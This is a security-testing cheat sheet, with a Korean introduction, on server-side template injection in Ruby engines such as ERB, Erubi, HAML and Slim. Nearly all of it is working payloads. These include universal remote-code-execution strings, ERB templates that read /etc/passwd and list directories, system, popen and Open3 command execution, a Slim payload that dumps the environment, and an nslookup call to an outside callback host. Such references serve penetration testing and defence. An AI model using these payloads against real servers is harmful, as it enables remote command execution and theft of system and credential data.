# Server Side Template Injection - Ruby

> Server-Side Template Injection (SSTI)은 공격자가 서버 측 템플릿에 악성 코드를 삽입해 서버에서 임의의 명령을 실행할 수 있는 취약점입니다. Ruby에서는 ERB (Embedded Ruby), Haml, liquid, Slim 같은 템플릿 엔진을 사용할 때, 특히 사용자 입력을 제대로 정제하거나 검증하지 않고 템플릿에 포함할 때 발생할 수 있습니다.

## Summary

- [Templating Libraries](#templating-libraries)
- [Universal Payloads](#universal-payloads)
- [Ruby](#ruby)
    - [Ruby - Basic injections](#ruby---basic-injections)
    - [Ruby - Retrieve /etc/passwd](#ruby---retrieve-etcpasswd)
    - [Ruby - List files and directories](#ruby---list-files-and-directories)
    - [Ruby - Remote Command execution](#ruby---remote-command-execution)
- [References](#references)

## Templating Libraries

| Template Name | Payload Format |
|---------------|----------------|
| Erb           | `<%= %>`       |
| Erubi         | `<%= %>`       |
| Erubis        | `<%= %>`       |
| HAML          | `#{ }`         |
| Liquid        | `{{ }}`        |
| Mustache      | `{{ }}`        |
| Slim          | `#{ }`         |

## Universal Payloads

Generic code injection payloads work for many Ruby-based template engines, such as Erb, Erubi, Erubis, HAML and Slim.

To use these payloads, wrap them in the appropriate tag.

```ruby
%x('id') # Rendered RCE
File.read("Y:/A:/"+%x('id')) # Error-Based RCE
1/(system("id")&&1||0) # Boolean-Based RCE
system("id && sleep 5") # Time-Based RCE
```

## Ruby

### Ruby - Basic injections

**ERB**:

```ruby
<%= 7 * 7 %>
```

**Slim**:

```ruby
#{ 7 * 7 }
```

### Ruby - Retrieve /etc/passwd

```ruby
<%= File.open('/etc/passwd').read %>
```

### Ruby - List files and directories

```ruby
<%= Dir.entries('/') %>
```

### Ruby - Remote Command execution

Execute code using SSTI for **Erb**,**Erubi**,**Erubis** engine.

```ruby
<%=(`nslookup oastify.com`)%>
<%= system('cat /etc/passwd') %>
<%= `ls /` %>
<%= IO.popen('ls /').readlines()  %>
<% require 'open3' %><% @a,@b,@c,@d=Open3.popen3('whoami') %><%= @b.readline()%>
<% require 'open4' %><% @a,@b,@c,@d=Open4.popen4('whoami') %><%= @c.readline()%>
```

Execute code using SSTI for **Slim** engine.

```powershell
#{ %x|env| }
```

## References

- [Ruby ERB Template Injection - Scott White & Geoff Walton - September 13, 2017](https://web.archive.org/web/20181119170413/https://www.trustedsec.com/2017/09/rubyerb-template-injection/)
- [Successful Errors: New Code Injection and SSTI Techniques - Vladislav Korchagin - January 3, 2026](https://github.com/vladko312/Research_Successful_Errors/blob/main/README.md)
